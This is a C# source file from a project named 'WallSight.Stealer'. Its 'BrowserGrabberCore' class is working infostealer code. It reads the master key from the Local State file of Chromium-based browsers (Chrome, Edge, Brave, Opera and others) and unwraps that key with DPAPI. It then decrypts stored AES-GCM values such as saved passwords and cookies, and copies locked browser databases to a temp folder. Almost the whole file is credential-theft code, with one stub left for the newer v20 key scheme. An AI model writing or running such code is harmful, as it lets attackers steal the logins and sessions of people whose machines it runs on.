using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.Win32;
using WallSight.Stealer.WinAPI;

namespace WallSight.Stealer.Core.Browsers;

public static class BrowserGrabberCore
{
    public static string? ReadEncryptedKey(string localStatePath)
    {
        try
        {
            string json = File.ReadAllText(localStatePath);
            using JsonDocument doc = JsonDocument.Parse(json);
            JsonElement root = doc.RootElement;
            if (!root.TryGetProperty("os_crypt", out JsonElement osCrypt))
                return null;
            if (osCrypt.TryGetProperty("app_bound_encrypted_key", out JsonElement appBound))
                return appBound.GetString();
            if (osCrypt.TryGetProperty("encrypted_key", out JsonElement encKey))
                return encKey.GetString();
            return null;
        }
        catch (System.Exception)
        {
            return null;
        }
    }

    public static byte[]? DecryptMasterKeyV10(byte[] encryptedKey)
    {
        try
        {
            int dpapiPrefixLen = 5;
            byte[] keyBlob = new byte[encryptedKey.Length - dpapiPrefixLen];
            Array.Copy(encryptedKey, dpapiPrefixLen, keyBlob, 0, keyBlob.Length);
            return ProtectedData.Unprotect(keyBlob, null, DataProtectionScope.CurrentUser);
        }
        catch (System.Exception)
        {
            return null;
        }
    }

    public static byte[]? GetMasterKeyV20(string exePath, string profilePath)
    {
        // TODO: реализовать получение ключа через app-bound encryption (v20)
        throw new NotImplementedException("v20 master key extraction is not implemented.");
    }

    public static string FindBrowserExePath(string browserName)
    {
        var exeMap = new Dictionary<string, string>
        {
            { "Chrome", "chrome.exe" },
            { "Edge", "msedge.exe" },
            { "Brave", "brave.exe" },
            { "Opera", "opera.exe" },
            { "OperaGX", "opera.exe" },
            { "Vivaldi", "vivaldi.exe" },
            { "Chromium", "chrome.exe" },
            { "ComodoDragon", "dragon.exe" },
            { "CocCoc", "coccoc.exe" },
            { "360Browser", "360browser.exe" },
        };
        if (!exeMap.TryGetValue(browserName, out string? exeName))
            throw new NotImplementedException(
                $"[FindBrowserExePath ERROR]: {browserName} not implemented in exeMap list"
            );

        string keyPath = $@"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{exeName}";
        using var key =
            Registry.LocalMachine.OpenSubKey(keyPath)
            ?? throw new KeyNotFoundException(
                $"[FindBrowserExePath ERROR]: Key '{keyPath}' doesn't exist in current registry"
            );

        return key.GetValue("")?.ToString() ?? string.Empty;
    }

    public static byte[]? DecryptValueBytes(byte[] encrypted, byte[] key)
    {
        if (encrypted == null || encrypted.Length < 28)
            return null;

        try
        {
            int offset = 0;
            if (
                encrypted.Length >= 3
                && encrypted[0] == 0x76
                && encrypted[1] == 0x31
                && (encrypted[2] == 0x30 || encrypted[2] == 0x31)
            )
                offset = 3;

            const int nonceLen = 12;
            const int tagLen = 16;

            if (encrypted.Length < offset + nonceLen + tagLen)
                return null;

            byte[] nonce = new byte[nonceLen];
            Array.Copy(encrypted, offset, nonce, 0, nonceLen);

            byte[] tag = new byte[tagLen];
            Array.Copy(encrypted, encrypted.Length - tagLen, tag, 0, tagLen);

            int cipherLen = encrypted.Length - offset - nonceLen - tagLen;
            if (cipherLen <= 0)
                return null;

            byte[] cipher = new byte[cipherLen];
            Array.Copy(encrypted, offset + nonceLen, cipher, 0, cipherLen);

            byte[] plain = new byte[cipherLen];
            using var aes = new AesGcm(key, tagLen);
            aes.Decrypt(nonce, cipher, tag, plain);
            return plain;
        }
        catch
        {
            return null;
        }
    }

    public static string? DecryptValue(byte[] encrypted, byte[] key)
    {
        var bytes = DecryptValueBytes(encrypted, key);
        return bytes == null ? null : Encoding.UTF8.GetString(bytes);
    }

    public static string CopyDatabaseToTemp(string dbPath, string suffix = "")
    {
        string tempDb = Path.Combine(Path.GetTempPath(), $"{Guid.NewGuid():N}_{suffix}");

        try
        {
            using var src = File.Open(
                dbPath,
                FileMode.Open,
                FileAccess.Read,
                FileShare.ReadWrite | FileShare.Delete
            );
            using var dst = File.Create(tempDb);
            src.CopyTo(dst);
        }
        catch (IOException)
        {
            if (!HandleHelper.CopyLockedFile(dbPath, tempDb))
                throw new IOException($"Failed to copy locked file: {dbPath}");
        }

        // Копируем WAL и SHM, если есть
        CopySidecarIfExists(dbPath + "-wal", tempDb + "-wal");
        CopySidecarIfExists(dbPath + "-shm", tempDb + "-shm");

        return tempDb;
    }

    private static void CopySidecarIfExists(string src, string dst)
    {
        if (!File.Exists(src))
            return;

        try
        {
            using var s = File.Open(
                src,
                FileMode.Open,
                FileAccess.Read,
                FileShare.ReadWrite | FileShare.Delete
            );
            using var d = File.Create(dst);
            s.CopyTo(d);
        }
        catch (IOException)
        {
            try
            {
                HandleHelper.CopyLockedFile(src, dst);
            }
            catch { }
        }
    }

    public static int IndexOf(byte[] source, byte[] pattern)
    {
        if (pattern.Length == 0)
            return 0;
        int max = source.Length - pattern.Length;
        for (int i = 0; i <= max; i++)
        {
            bool found = true;
            for (int j = 0; j < pattern.Length; j++)
            {
                if (source[i + j] != pattern[j])
                {
                    found = false;
                    break;
                }
            }
            if (found)
                return i;
        }
        return -1;
    }

    public static byte[] ComputeSha1Hash(byte[] data)
    {
        using var sha1 = SHA1.Create();
        return sha1.ComputeHash(data);
    }
}
